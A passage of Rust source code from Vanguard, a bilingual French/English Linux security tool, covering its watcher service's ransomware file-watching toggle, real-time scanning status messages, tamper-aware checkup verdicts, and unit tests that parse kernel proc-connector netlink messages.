        "Veille anti-rançongiciel allumée : {} changement(s) de fichiers vu(s), {} rafale(s), {} rançongiciel(s) arrêté(s).",
        "Ransomware watch on: {} file change(s) seen, {} burst(s), {} ransomware stopped.",
        e.rancon_changements,
        e.rancon_rafales,
        e.rancon_gels
    );
    if let Some(r) = &e.rancon_sans {
        phrase += &trf!(" Surveillance partielle : {r}.", " Partial monitoring: {r}.");
    }
    if e.rancon_perdus > 0 {
        phrase += &trf!(
            " {} changement(s) de fichiers perdu(s), non vérifié(s).",
            " {} file change(s) lost and not checked.",
            e.rancon_perdus
        );
    }
    (phrase, e.rancon_sans.is_some() || e.rancon_perdus > 0)
}

/// `vanguard veilleur rancongiciel [on|off]`.
fn commande_rancon(sous_etat: Option<&str>) {
    titre(tr!("Veilleur : rançongiciels", "Watcher: ransomware"));
    match sous_etat {
        Some("on") => {
            if !voulu() && crate::machine::linux::natif::unite_activee(UNITE, true) != Some(true) {
                trp!(
                    "  Allume d'abord le veilleur : « vanguard veilleur on » (il propose la surveillance des fichiers).",
                    "  Turn the watcher on first: “vanguard watcher on” (it offers file watching)."
                );
                return;
            }
            if rancon_voulu() {
                trp!(
                    "  {VERT}✔{RESET} La surveillance des fichiers est déjà allumée.",
                    "  {VERT}✔{RESET} File watching is already on."
                );
                return;
            }
            afficher_aligne("  ", texte_accord_rancon(), 2, "");
            if demander(tr!("\n  Allumer ? [o/N] : ", "\n  Turn it on? [y/N]: ")).oui() {
                activer_rancon();
            } else {
                trp!("  Rien n'est changé.", "  Nothing is changed.");
            }
        }
        Some("off") => couper_rancon(),
        _ => {
            let etat = lire_etat();
            let message = if !rancon_voulu() {
                tr!(
                    "Surveillance des fichiers : coupée. « vanguard veilleur rancongiciel on » l'allume (le veilleur doit être allumé).",
                    "File watching: off. “vanguard watcher ransomware on” turns it on (the watcher must be on)."
                )
                .to_string()
            } else if let Some(e) = etat.filter(|e| vivant_d_apres(e, maintenant())) {
                etat_des_dossiers(&e).0
            } else {
                tr!(
                    "Surveillance des fichiers : voulue, mais le veilleur n'est pas vu en marche.",
                    "File watching: wanted, but the watcher is not seen running."
                )
                .to_string()
            };
            afficher_aligne("  ", &message, 4, "");
        }
    }
}

/// Coupe la surveillance des fichiers (dégèle ce qui restait gelé), puis redémarre le service.
fn couper_rancon() {
    if !rancon_voulu() {
        // Noté coupé par la personne : un état douteux ne se dit plus. Jamais voulue : rien à noter.
        if voulues::souvenir(Defense::Rancongiciel) != voulues::Souvenir::Jamais {
            voulues::noter(Defense::Rancongiciel, false);
        }
        trp!(
            "  {VERT}✔{RESET} La surveillance des fichiers est déjà coupée.",
            "  {VERT}✔{RESET} File watching is already off."
        );
        return;
    }
    if let Some(e) = lire_etat()
        && !e.pids_geles.is_empty()
    {
        reponse::reprendre(&e.pids_geles);
    }
    // L'arrêt noté avant que la marque ne parte (voir `oublier_le_choix`).
    voulues::noter(Defense::Rancongiciel, false);
    let _ = std::fs::remove_file(fichier_rancon_voulu());
    let _ = super::dbus::actions::utilisateur(super::dbus::actions::Geste::RedemarrerSiActive, UNITE);
    trp!(
        "  {VERT}✔{RESET} Surveillance des fichiers coupée (le veilleur continue d'observer lancements et connexions).",
        "  {VERT}✔{RESET} File watching off (the watcher keeps observing launches and connections)."
    );
}

#[cfg(test)]
fn precision_de(activee: Option<bool>, vivant: bool, pause: bool) -> &'static str {
    etat_de(activee, vivant, pause).0
}

/// La précision et son allure, dans le même `match`. Voulu mais à l'arrêt (peut-être tué par un autre programme) ou
/// en pause : dégradé ; l'unité qu'on ne sait pas lire est dite coupée, comme dans le texte.
fn etat_de(activee: Option<bool>, vivant: bool, pause: bool) -> (&'static str, crate::protection::Allure) {
    use crate::protection::Allure;
    match (activee, vivant, pause) {
        (Some(true), true, true) => (
            tr!("allumé, en pause (temps réel)", "on, paused (real-time off)"),
            Allure::Degrade,
        ),
        (Some(true), true, false) => (tr!("allumé", "on"), Allure::Allume),
        (Some(true), false, _) => (tr!("allumé, à l'arrêt", "on, stopped"), Allure::Degrade),
        _ => (tr!("coupé", "off"), Allure::Eteint),
    }
}

/// Chaque précision que `etat_de` peut écrire, dans la langue du moment, avec son allure.
#[cfg(test)]
pub(crate) fn etats_possibles() -> Vec<(&'static str, crate::protection::Allure)> {
    let mut v = Vec::new();
    for activee in [Some(true), Some(false), None] {
        for vivant in [true, false] {
            for pause in [true, false] {
                let e = etat_de(activee, vivant, pause);
                if !v.contains(&e) {
                    v.push(e);
                }
            }
        }
    }
    v
}

/// Le temps réel des fichiers en une phrase, pour l'écran de l'antivirus : l'état écrit par le veilleur s'il tourne,
/// sinon pourquoi rien n'est surveillé. Des fichiers lus, rien de lancé.
pub(crate) fn etat_des_fichiers() -> (bool, String) {
    let (etat, doute) = lire_etat_dans(&crate::socle::dossier_local());
    let etat = etat.filter(|e| vivant_d_apres(e, maintenant()));
    let pause = crate::protection::temps_reel::coupure();
    let verifie = doute.is_none() && pause.is_none() && etat.as_ref().is_some_and(|e| fichiers_suivis(&e.fichiers));
    let mut phrase = match (doute, etat) {
        (Some(d), _) => trf!(
            "Temps réel des fichiers : non vérifié, {d}.",
            "Real-time file scanning: not verified, {d}."
        ),
        (None, Some(e)) => e.fichiers.phrase(),
        (None, None) if voulu() => tr!(
            "Temps réel des fichiers : arrêté, le veilleur est allumé mais ne tourne pas (voir le bilan).",
            "Real-time file scanning: stopped, the watcher is on but not running (see the checkup)."
        )
        .to_string(),
        (None, None) => tr!(
            "Temps réel des fichiers : arrêté, il passe par le veilleur, coupé ; « vanguard veilleur on » l'allume (Linux 5.13 et plus).",
            "Real-time file scanning: stopped, it runs in the watcher, which is off; “vanguard watcher on” turns it on (Linux 5.13 and later)."
        )
        .to_string(),
    };
    if let Some(c) = pause {
        phrase.push(' ');
        phrase.push_str(&trf!(
            "Temps réel en pause {} : rien n'est examiné.",
            "Real-time paused {}: nothing is scanned.",
            crate::protection::temps_reel::echeance(&c)
        ));
    }
    (verifie, phrase)
}

fn fichiers_suivis(f: &fichiers::Releve) -> bool {
    f.actif
        && f.coupure.is_none()
        && f.sans.is_none()
        && !f.dossiers.is_empty()
        && f.refuses.is_empty()
        && f.perdus.is_empty()
        && !f.incomplet()
        && f.non_verifies == 0
}

/// La précision de la ligne du menu : des fichiers lus, rien de lancé.
pub(crate) fn precision() -> &'static str {
    precision_et_allure().0
}

/// La précision de la ligne et son allure (`protection --json`), d'une seule lecture.
pub(crate) fn precision_et_allure() -> (&'static str, crate::protection::Allure) {
    let activee = crate::machine::linux::natif::unite_activee(UNITE, true);
    let vivant = lire_etat().is_some_and(|e| vivant_d_apres(&e, maintenant()));
    etat_de(activee, vivant, crate::protection::temps_reel::coupure().is_some())
}

/// Le constat du bilan.
///
/// Voulu ou non, c'est l'état scellé des défenses voulues qui le dit (`voulues`) ; vivant, c'est un état scellé
/// frais, et un processus qui lance le programme de l'unité, lui-même celui que Vanguard a posé (`programmes_poses`).
fn constat() -> Constat {
    use crate::voulues::Souvenir;
    let activee = crate::machine::linux::natif::unite_activee(UNITE, true);
    let dossier = crate::socle::dossier_local();
    let (etat, doute_etat) = lire_etat_dans(&dossier);
    let etat_cru = doute_etat.is_none();
    let maintenant = maintenant();
    let programme = programme_de_l_unite();
    let vivant = etat
        .as_ref()
        .is_some_and(|e| vivant_selon(e, maintenant, programme.as_deref()));
    let doute = doute_etat.or_else(|| {
        let e = etat.as_ref().filter(|e| frais(e, maintenant) && en_marche(e))?;
        match &programme {
            None => Some(
                tr!(
                    "son unité ne se lit pas, ou n'est plus celle de Vanguard",
                    "its unit cannot be read, or is no longer Vanguard's"
                )
                .to_string(),
            ),
            Some(p) if !lance_le_programme(e.pid, Some(p)) => Some(
                tr!(
                    "le processus noté ne lance pas le programme de l'unité : un autre programme, ou le veilleur d'avant une mise à jour",
                    "the noted process does not run the unit's program: another program, or the watcher from before an update"
                )
                .to_string(),
            ),
            Some(_) => None,
        }
    });
    let marque = fichier_voulu().is_file();
    let souvenir = voulues::souvenir(Defense::Veilleur);
    // Allumé sans la marque ou sans rien de noté (un dossier de Vanguard refait, une version d'avant) : le choix est
    // noté, sa disparition se verra.
    if activee == Some(true) && (!marque || souvenir == Souvenir::Jamais) {
        marquer(&fichier_voulu());
        voulues::adopter(Defense::Veilleur);
    }
    let verdict = voulues::juger(marque, activee == Some(true), &souvenir);
    let rancon_marque = fichier_rancon_voulu().is_file();
    // Allumée par une version d'avant : notée voulue, sa marque effacée ne la coupe plus en silence.
    if rancon_marque {
        voulues::adopter_d_avant_dans(&crate::socle::dossier_local(), Defense::Rancongiciel);
    }
    let rancon = voulues::juger(rancon_marque, false, &voulues::souvenir(Defense::Rancongiciel));
    // Le programme et l'unité comparés à ceux que Vanguard a posés : un autre programme ou une unité changée passe
    // avant tout ; un « non vérifié » s'ajoute au constat, sans cacher ce que dit l'état.
    let identite = match (activee, &programme) {
        (Some(true), Some(p)) => crate::programmes_poses::constat(
            crate::programmes_poses::Tache::Veilleur,
            p,
            &std::fs::read(fichier_unite()),
        ),
        _ => None,
    };
    if let Some(c) = identite.as_ref().filter(|c| c.probleme == Some(Niveau::Eleve)) {
        return c.clone();
    }
    if activee == Some(true)
        && let Some(pid) = ancien_veilleur(&dossier, programme.as_deref())
    {
        return juger_ancien(pid);
    }
    let noyau = release_du_noyau().and_then(|r| noyau_suffisant(&r));
    let mut c = juger_etat(
        &verdict,
        activee,
        etat.as_ref(),
        vivant,
        noyau,
        doute.as_deref(),
        &rancon,
    );
    if let Some(i) = identite {
        c = avec_identite(c, &i);
    }
    relecture_au_bilan(
        rallumer_si_coupe(c, vivant, etat.as_ref(), etat_cru),
        vivant,
        etat.as_ref(),
    )
}

/// Le constat du veilleur `c`, avec ce que dit l'identité de son programme (`programmes_poses`, jamais un élevé :
/// celui-là passe avant tout). Un doute sur le programme s'ajoute sans défaire un problème déjà prouvé : un non
/// vérifié ne retire aucun point (`audit::score`), le problème garde les siens. Un problème prouvé du programme (un
/// remplacement vérifié) reste vérifié.
fn avec_identite(mut c: Constat, i: &Constat) -> Constat {
    c.message.push(' ');
    c.message.push_str(&i.message);
    let prouve = |x: &Constat| x.verifie && x.probleme.is_some_and(|n| n >= Niveau::Moyen);
    c.verifie = prouve(&c) || prouve(i) || (c.verifie && i.verifie);
    c.probleme = c.probleme.max(i.probleme);
    c
}

/// A (relecture AV5) : des fichiers sont arrivés sans être vus (file pleine, débordement du noyau) et la relecture
/// ne les a pas encore tous repris : ils ne sont pas examinés, c'est un problème au bilan, plus une remarque. La
/// phrase de l'état dit déjà lesquels et pourquoi ; le niveau seul monte.
fn relecture_au_bilan(c: Constat, vivant: bool, etat: Option<&Etat>) -> Constat {
    let Some(f) = etat.map(|e| &e.fichiers).filter(|f| vivant && f.incomplet()) else {
        return c;
    };
    // Une perte pas reprise (même abandonnée, dossier trop grand) est un problème ; un dossier trop grand pour être
    // relu (sans perte) est seulement dit non vérifié, la passe horaire le couvre en partie.
    // Une perte est un fait (vérifié, moyen au moins) ; sans perte, ce qui n'est pas relu rend le constat non
    // vérifié, sauf un problème déjà prouvé, qui garde ses points (un non vérifié n'en retire aucun, `audit::score`).
    let probleme = if f.en_retard() {
        c.probleme.max(Some(Niveau::Moyen))
    } else {
        c.probleme
    };
    // La perte est un fait quel que soit le doute déjà fusionné (identité du programme, veille anti-rançongiciel) :
    // l'ordre des fusions ne la rend jamais « non vérifiée ». Un rapport de perte ne peut que baisser la note : le
    // compter ne donne rien à qui sèmerait le doute.
    let prouve = f.en_retard() || (c.verifie && c.probleme.is_some_and(|n| n >= Niveau::Moyen));
    Constat {
        probleme,
        verifie: prouve,
        ..c
    }
}

/// F3 (relecture AV5) : un veilleur vivant dont le temps réel des fichiers a été coupé par le filtre d'appels système
/// (une unité d'avant une mise à jour) n'est pas « allumé ✔ » : la personne avait dit oui au temps réel, c'est un
/// problème, avec son remède. Seulement si rien de plus grave n'a déjà sa correction. `etat_cru` : l'état lui-même
/// n'est pas en doute ; la coupure qu'il dit est alors un fait, vérifié quel que soit le doute déjà fusionné (identité
/// du programme, veille anti-rançongiciel) : l'ordre des fusions ne la rend jamais « non vérifiée », et un programme
/// qui sème le doute sur la liste des copies ne rend pas ses points.
fn rallumer_si_coupe(c: Constat, vivant: bool, etat: Option<&Etat>, etat_cru: bool) -> Constat {
    if !vivant || etat.is_none_or(|e| e.fichiers.coupure.is_none()) || c.correctif.is_some() {
        return c;
    }
    let probleme = c.probleme.max(Some(Niveau::Moyen));
    let verifie = c.verifie || etat_cru;
    Constat { probleme, verifie, ..c }.manuel(
        tr!(
            "Rallumer le temps réel des fichiers (l'unité remise à jour, un accord)",
            "Turn real-time file scanning back on (the unit updated, one consent)"
        ),
        &["vanguard veilleur on"],
    )
}

/// Le veilleur d'avant une mise à jour tourne encore (processus `pid`) : il voit toujours, mais avec l'ancien
/// programme, et il écrit son état comme avant (sans sceau, jusqu'à la 0.87). Ni « à l'arrêt », ni « falsifié » :
/// dit, avec le remède, jamais compté comme vérifié.
fn juger_ancien(pid: u32) -> Constat {
    Constat {
        verifie: false,
        ..alerte(
            "Surveillance",
            Niveau::Info,
            trf!(
                "Le veilleur tourne encore la version d'avant une mise à jour (processus {pid}) : il observe toujours, mais ce qu'il dit de lui n'est pas vérifié tant qu'il n'est pas relancé.",
                "The watcher still runs the version from before an update (process {pid}): it still watches, but what it says about itself is not checked until it is restarted."
            ),
        )
    }
    .manuel(
        tr!(
            "Le relancer : systemctl --user restart vanguard-veilleur (ou fermer puis rouvrir la session)",
            "Restart it: systemctl --user restart vanguard-veilleur (or sign out and back in)"
        ),
        &["systemctl --user restart vanguard-veilleur"],
    )
}

fn date(ts: i64) -> String {
    chrono::DateTime::from_timestamp(ts, 0).map_or_else(String::new, |d| {
        d.with_timezone(&chrono::Local).format("%d/%m %H:%M").to_string()
    })
}

/// L'état du veilleur au bilan, d'après ce qui a été lu : le choix (`voulues::juger` : marque, unité activée, état
/// scellé des défenses voulues), unité activée (`None` : pas de systemd de l'utilisateur), état écrit par le service,
/// service vivant, noyau assez récent, pourquoi l'état ou le processus ne peuvent pas être crus, et le choix de la
/// veille anti-rançongiciel.
fn juger_etat(
    voulu: &voulues::Verdict,
    activee: Option<bool>,
    etat: Option<&Etat>,
    vivant: bool,
    noyau: Option<bool>,
    doute: Option<&str>,
    rancon: &voulues::Verdict,
) -> Constat {
    use voulues::Verdict as V;
    const CAT: &str = "Surveillance";
    let Some(activee) = activee else {
        return impossible(
            CAT,
            tr!(
                "veilleur : systemd de l'utilisateur introuvable",
                "watcher: user systemd not found"
            ),
        );
    };
    match (activee, voulu, etat.filter(|_| vivant)) {
        (false, V::PasVoulue(quand), _) => {
            let mut texte = match quand {
                None => tr!(
                    "Veilleur des lancements et des connexions : coupé, comme par défaut ; « vanguard veilleur on » l'allume (Linux 6.6 et plus).",
                    "Watcher of launches and connections: off, as by default; “vanguard watcher on” turns it on (Linux 6.6 and later)."
                )
                .to_string(),
                Some(q) => trf!(
                    "Veilleur des lancements et des connexions : coupé par Vanguard le {q} ; « vanguard veilleur on » le rallume.",
                    "Watcher of launches and connections: turned off by Vanguard on {q}; “vanguard watcher on” turns it back on."
                ),
            };
            if noyau == Some(false) {
                texte.push(' ');
                texte.push_str(tr!(
                    "Ce noyau est plus ancien : il ne s'allumerait pas.",
                    "This kernel is older: it would not turn on."
                ));
            }
            ok(CAT, texte)
        }
        (false, V::CoupeeHors(depuis), _) => alerte(
            CAT,
            Niveau::Eleve,
            match depuis {
                Some(depuis) => trf!(
                    "Le veilleur que vous aviez allumé (le {depuis}) a été coupé sans passer par Vanguard : son unité est retirée ou désactivée, la trace de votre choix a disparu, et Vanguard n'a noté aucun arrêt. Un logiciel malveillant coupe d'abord ce qui le surveille.",
                    "The watcher you had turned on (on {depuis}) was cut without going through Vanguard: its unit is removed or disabled, the record of your choice disappeared, and Vanguard noted no stop. Malware first cuts what watches it."
                ),
                None => tr!(
                    "Le veilleur est coupé, et la note de Vanguard sur vos défenses a été modifiée ou effacée hors de Vanguard : un programme a pu le couper puis effacer ce qui le montrait. Un logiciel malveillant coupe d'abord ce qui le surveille.",
                    "The watcher is off, and Vanguard's record of your defenses was changed or deleted outside Vanguard: a program may have switched it off and then erased what showed it. Malware first cuts what watches it."
                )
                .to_string(),
            },
        )
        .manuel(
            tr!(
                "Le rallumer : vanguard veilleur on ; si c'est vous qui l'avez coupé, vanguard veilleur off pour que Vanguard le note",
                "Turn it back on: vanguard watcher on; if you turned it off yourself, vanguard watcher off so Vanguard notes it"
            ),
            &["vanguard veilleur on"],
        ),
        (false, V::NonVerifiee(d), _) => impossible(
            CAT,
            &trf!(
                "veilleur coupé, et la note de Vanguard sur vos défenses ({}) {} : rien ne montre que c'est vous qui l'avez coupé",
                "watcher off, and Vanguard's record of your defenses ({}) {}: nothing shows it was you who turned it off",
                voulues::FICHIER,
                d.texte()
            ),
        )
        .manuel(
            tr!(
                "vanguard veilleur on le rallume ; vanguard veilleur off note que vous n'en voulez pas",
                "vanguard watcher on turns it back on; vanguard watcher off notes that you do not want it"
            ),
            &[],
        ),
        (false, V::Voulue, _) => alerte(
            CAT,
            Niveau::Eleve,
            tr!(
                "Le veilleur que vous aviez allumé n'est plus activé : son unité a été retirée ou désactivée. Une mise à jour du système peut l'avoir fait ; un logiciel malveillant aussi, qui coupe d'abord ce qui le surveille.",
                "The watcher you had turned on is no longer enabled: its unit was removed or disabled. A system update may have done it; so may malware, which first cuts what watches it."
            ),
        )
        .manuel(
            tr!(
                "Le rallumer : vanguard veilleur on ; si c'est vous qui l'avez coupé, vanguard veilleur off pour que Vanguard l'oublie",
                "Turn it back on: vanguard watcher on; if you turned it off yourself, vanguard watcher off so Vanguard forgets it"
            ),
            &["vanguard veilleur on"],
        ),
        (true, _, Some(e)) => {
            let mut texte = trf!(
                "Veilleur allumé depuis le {} : {} lancement(s) vu(s), dont {} lu(s) en entier, {} par leur nom seul, {} parti(s) avant lecture (jamais comptés sains) et {} non lu(s) en rafale ; {} connexion(s) fermée(s).",
                "Watcher on since {}: {} launch(es) seen, of which {} read in full, {} by their name only, {} gone before reading (never counted safe) and {} not read in a burst; {} closed connection(s).",
                date(e.depuis),
                e.lancements,
                e.lus,
                e.noms_seuls,
                e.partis,
                e.non_lus,
                e.prises
            );
            let (mut rancon_manque, mut rancon_doute) = (false, false);
            let mut ajouter = |t: String| {
                texte.push(' ');
                texte.push_str(&t);
            };
            if e.non_haches > 0 {
                ajouter(trf!(
                    "{} demande(s) d’empreinte sans résultat. Empreinte non vérifiée.",
                    "{} fingerprint request(s) returned no result. Fingerprint not checked.",
                    e.non_haches
                ));
            }
            if e.sans_programme > 0 {
                ajouter(trf!(
                    "Parmi les lus en entier, {} d'un autre compte jugé(s) sur leur ligne de commande seule : leur programme ne se lit pas sans droits, et le dossier d'où il part n'est pas vérifié.",
                    "Among those read in full, {} from another account judged on their command line only: their program cannot be read without rights, and the folder it starts from is not checked.",
                    e.sans_programme
                ));
            }
            if e.en_pause {
                ajouter(
                    tr!(
                        "En pause : la protection en temps réel est coupée, rien n'est noté ni notifié.",
                        "Paused: real-time protection is off, nothing is noted or notified."
                    )
                    .to_string(),
                );
            }
            if e.perdus > 0 {
                ajouter(trf!(
                    "{} débordement(s) du tampon : des événements perdus, non vérifiés.",
                    "{} buffer overrun(s): events lost, not checked.",
                    e.perdus
                ));
            }
            if let Some(l) = &e.listes {
                ajouter(trf!(
                    "Connexions jugées en partie : {l}.",
                    "Connections partly judged: {l}."
                ));
            }
            if let Some(p) = &e.sans_prises {
                ajouter(trf!(
                    "Connexions fermées non vues : {p}",
                    "Closed connections not seen: {p}"
                ));
            }
            if e.masque {
                ajouter(
                    tr!(
                        "/proc ne montre que vos programmes (hidepid) : ceux des autres comptes comptent parmi les partis.",
                        "/proc only shows your programs (hidepid): those of other accounts count among the gone ones."
                    )
                    .to_string(),
                );
            }
            if e.connus_arretes > 0 {
                ajouter(trf!(
                    "{} malware connu(s) arrêté(s) à son lancement (vanguard veilleur connus).",
                    "{} known malware stopped as it started (vanguard watcher known).",
                    e.connus_arretes
                ));
            }
            // Le temps réel des fichiers : les dossiers surveillés, ce qui n'a pas pu être vérifié, ou pourquoi il
            // ne tourne pas.
            ajouter(e.fichiers.phrase());
            // La veille anti-rançongiciel : son état, ses rafales, les rançongiciels arrêtés.
            if e.rancon_actif {
                let (phrase, doute) = etat_des_dossiers(e);
                rancon_doute = doute;
                ajouter(phrase);
            } else if let Some(r) = &e.rancon_sans {
                // La veille n'a pas démarré : elle manque et les fichiers ne sont pas vérifiés.
                rancon_manque = true;
                rancon_doute = true;
                ajouter(trf!(
                    "Veille anti-rançongiciel voulue mais inactive : {r}.",
                    "Ransomware watch wanted but inactive: {r}."
                ));
            } else if matches!(rancon, V::Voulue | V::CoupeeHors(_)) {
                // Voulue, notée, et pourtant pas en marche : le service a démarré sans la voir voulue (sa note effacée
                // hors de Vanguard, par exemple). Jamais tu : c'est elle qui arrête un rançongiciel.
                rancon_manque = true;
                ajouter(
                    tr!(
                        "Veille anti-rançongiciel voulue, mais pas en marche dans le veilleur : sa note a pu être effacée hors de Vanguard. systemctl --user restart vanguard-veilleur la reprend.",
                        "Ransomware watch wanted, but not running in the watcher: its note may have been deleted outside Vanguard. systemctl --user restart vanguard-veilleur resumes it."
                    )
                    .to_string(),
                );
            } else if let V::NonVerifiee(d) = rancon {
                rancon_doute = true;
                ajouter(trf!(
                    "Veille anti-rançongiciel coupée, et la note de Vanguard sur vos défenses {} : rien ne montre que c'est vous qui l'avez coupée (vanguard veilleur rancongiciel on la rallume, off le note).",
                    "Ransomware watch off, and Vanguard's record of your defenses {}: nothing shows it was you who turned it off (vanguard watcher ransomware on turns it back on, off notes it).",
                    d.texte()
                ));
            }
            if !e.pids_geles.is_empty() {
                ajouter(trf!(
                    "{} programme(s) resté(s) gelé(s) : vanguard veilleur rancongiciel off les reprend.",
                    "{} program(s) left frozen: vanguard watcher ransomware off resumes them.",
                    e.pids_geles.len()
                ));
            }
            // La veille voulue mais absente vaut une alerte moyenne, même si son démarrage a échoué.
            // En pause, sans fins de prises, avec des pertes ou des listes manquantes : une partie n'est pas vérifiée.
            // Le signe n'est donc pas vert (la note ne change pas), comme pour la protection en temps réel coupée.
            // Absente sans doute : un fait, que les empreintes manquées ne ramènent pas à un doute à 0 point.
            if rancon_manque && !rancon_doute {
                alerte(CAT, Niveau::Moyen, texte)
            } else if rancon_doute || e.non_haches > 0 {
                let niveau = if rancon_manque { Niveau::Moyen } else { Niveau::Info };
                Constat {
                    verifie: false,
                    ..alerte(CAT, niveau, texte)
                }
            } else if e.en_pause || e.sans_prises.is_some() || e.perdus > 0 || e.listes.is_some() {
                alerte(CAT, Niveau::Info, texte)
            } else {
                ok(CAT, texte)
            }
        }
        (true, _, None) => {
            let raison = doute
                .or_else(|| etat.and_then(|e| e.raison_arret.as_deref()))
                .map_or_default(|r| format!(" ({r})"));
            // L'état lu, sans doute, et pas vivant : un fait constaté (battement périmé, processus absent), moyen et
            // vérifié ; l'arrêter ne fait pas monter la note. Non vérifié seulement quand l'état ne se lit pas ou
            // n'est pas cru.
            let constate = etat.is_some() && doute.is_none();
            let message = if constate {
                trf!(
                    "Veilleur allumé mais à l'arrêt{raison} : rien n'est vu en ce moment.",
                    "Watcher on but stopped{raison}: nothing is seen right now."
                )
            } else {
                trf!(
                    "Veilleur allumé mais à l'arrêt{raison} : non vérifié, rien n'est vu en ce moment.",
                    "Watcher on but stopped{raison}: not checked, nothing is seen right now."
                )
            };
            Constat {
                verifie: constate,
                ..alerte(CAT, Niveau::Moyen, message)
            }
            .manuel(
                tr!(
                    "Le relancer : vanguard veilleur on ; journalctl --user -u vanguard-veilleur dit pourquoi il s'est arrêté",
                    "Start it again: vanguard watcher on; journalctl --user -u vanguard-veilleur tells why it stopped"
                ),
                &["vanguard veilleur on"],
            )
        }
    }
}

#[allow(
    clippy::arithmetic_side_effects,
    clippy::as_conversions,
    reason = "essais : y déborder fait échouer l'essai"
)]
#[cfg(test)]
mod tests {
    use super::*;
    use proptest::prelude::*;
    use std::net::{Ipv4Addr, Ipv6Addr};

    #[test]
    fn suivi_des_fichiers_incomplet() {
        let mut f = fichiers::Releve::default();
        assert!(!fichiers_suivis(&f));
        f.dossiers.push("essai".into());
        f.actif = true;
        assert!(fichiers_suivis(&f));
        f.refuses.push("autre".into());
        assert!(!fichiers_suivis(&f));
        f.refuses.clear();
        f.a_reprendre = 1;
        assert!(!fichiers_suivis(&f));
        f.a_reprendre = 0;
        f.non_verifies = 1;
        assert!(!fichiers_suivis(&f));
    }

    /// Décidé : l'allumage dit en une ligne, dans les deux langues, que le veilleur surveille aussi les fichiers des
    /// dossiers à risque ; l'explication au-dessus les nomme.
    #[test]
    fn l_allumage_dit_les_fichiers() {
        for (ligne, explique, mot) in [
            (aussi_les_fichiers(), explication(), "fichiers"),
            (
                crate::langue::en_anglais(aussi_les_fichiers),
                crate::langue::en_anglais(explication),
                "files",
            ),
        ] {
            assert!(ligne.contains(mot), "{ligne}");
            assert!(ligne.chars().count() <= crate::ui::LARGEUR, "{ligne}");
            assert!(!ligne.contains('\n'), "une seule ligne : {ligne}");
            assert!(
                explique.contains("~/.local/bin") && explique.contains("~/.config/autostart"),
                "{explique}"
            );
        }
        assert_ne!(aussi_les_fichiers(), crate::langue::en_anglais(aussi_les_fichiers));
    }

    /// R5 (choix de l'auteur) : l'accord dit qu'aucun serveur n'est gardé et que Vanguard ne se met plus à jour.
    #[test]
    fn l_accord_r5_dit_sans_serveurs_ni_mise_a_jour() {
        let t = texte_accord_isolement();
        assert!(t.contains("Aucun serveur de Vanguard n'est gardé"), "{t}");
        assert!(
            t.contains("ne se met plus à jour") && t.contains("jusqu'à la levée"),
            "{t}"
        );
        assert!(!t.contains("HTTPS"), "{t}");
    }

    // Les octets du noyau, écrits à la main dans l'ordre de cette machine.

    fn entete(longueur: usize, genre: u16) -> Vec<u8> {
        let mut o = Vec::new();
        o.extend_from_slice(&u32::try_from(longueur).unwrap().to_ne_bytes());
        o.extend_from_slice(&genre.to_ne_bytes());
        o.extend_from_slice(&[0; 10]);
        o
    }

    /// Un message du connecteur : cn_msg (idx, val, seq, ack, longueur) puis proc_event (what, cpu, horodatage,
    /// données de 24 octets).
    fn message_proc(idx: u32, seq: u32, ack: u32, what: u32, donnees: [u32; 6]) -> Vec<u8> {
        let mut corps = Vec::new();
        for v in [idx, CN_VAL_PROC, seq, ack] {
            corps.extend_from_slice(&v.to_ne_bytes());
        }
        corps.extend_from_slice(&40u16.to_ne_bytes());
        corps.extend_from_slice(&0u16.to_ne_bytes());
        corps.extend_from_slice(&what.to_ne_bytes());
        corps.extend_from_slice(&3u32.to_ne_bytes());
        corps.extend_from_slice(&123_456_789u64.to_ne_bytes());
        for v in donnees {
            corps.extend_from_slice(&v.to_ne_bytes());
        }
        let mut o = entete(16 + corps.len(), NLMSG_DONE);
        o.extend(corps);
        assert_eq!(o.len(), 76);
        o
    }

    #[test]
    fn accuse_de_notre_abonnement() {
        // Le seq de l'accusé est le compteur du noyau (0x10ca), pas le nôtre : seul ack = jeton + 1 compte.
        let jeton = 0x8000_1234;
        let o = message_proc(1, 0x10ca, jeton + 1, PROC_EVENT_NONE, [0; 6]);
        let e = lire_evenements_proc(&o);
        assert_eq!(
            e,
            [EvenementProc::Accuse {
                seq: 0x10ca,
                ack: jeton + 1,
                err: 0
            }]
        );
        assert_eq!(notre_accuse(&e[0], jeton), Some(0));
        let refuse = lire_evenements_proc(&message_proc(1, 7, jeton + 1, PROC_EVENT_NONE, [1, 0, 0, 0, 0, 0]));
        assert_eq!(notre_accuse(&refuse[0], jeton), Some(1));
        // L'accusé d'un autre abonné (ack = 1, ou un autre jeton) ne prouve rien.
        for ack in [1, jeton, jeton + 2] {
            let etranger = lire_evenements_proc(&message_proc(1, 0x10cb, ack, PROC_EVENT_NONE, [0; 6]));
            assert_eq!(notre_accuse(&etranger[0], jeton), None);
        }
        let lancement = lire_evenements_proc(&message_proc(1, 0, jeton + 1, PROC_EVENT_EXEC, [3, 3, 0, 0, 0, 0]));
        assert_eq!(notre_accuse(&lancement[0], jeton), None);
        assert!(jeton_d_abonnement() >= 0x8000_0000 && jeton_d_abonnement() < u32::MAX);
    }

    #[test]
    fn fourche_lancement_fin_et_fils_ignores() {
        let fourche = message_proc(1, 0, 0, PROC_EVENT_FORK, [100, 100, 200, 200, 0, 0]);
        let fil = message_proc(1, 0, 0, PROC_EVENT_FORK, [100, 100, 201, 200, 0, 0]);
        let lancement = message_proc(1, 0, 0, PROC_EVENT_EXEC, [200, 200, 0, 0, 0, 0]);
        let fin = message_proc(1, 0, 0, PROC_EVENT_EXIT, [200, 200, 0, 17, 100, 100]);
        let fin_de_fil = message_proc(1, 0, 0, PROC_EVENT_EXIT, [201, 200, 0, 17, 100, 100]);
        assert_eq!(
            lire_evenements_proc(&fourche),
            [EvenementProc::Fourche {
                parent: 100,
                enfant: 200
            }]
        );
        assert_eq!(lire_evenements_proc(&fil), [EvenementProc::Autre]);
        assert_eq!(
            lire_evenements_proc(&lancement),
            [EvenementProc::Lancement { pid: 200 }]
        );
        assert_eq!(
            lire_evenements_proc(&fin),
            [EvenementProc::Fin {
                pid: 200,
                parent: Some(100),
                code: 0
            }]
        );
        assert_eq!(lire_evenements_proc(&fin_de_fil), [EvenementProc::Autre]);
    }

    #[test]
    fn plusieurs_messages_et_messages_abimes() {
        let mut tampon = message_proc(1, 0, 0, PROC_EVENT_EXEC, [1, 1, 0, 0, 0, 0]);
        tampon.extend(message_proc(1, 0, 0, PROC_EVENT_EXEC, [2, 2, 0, 0, 0, 0]));
        assert_eq!(
            lire_evenements_proc(&tampon),
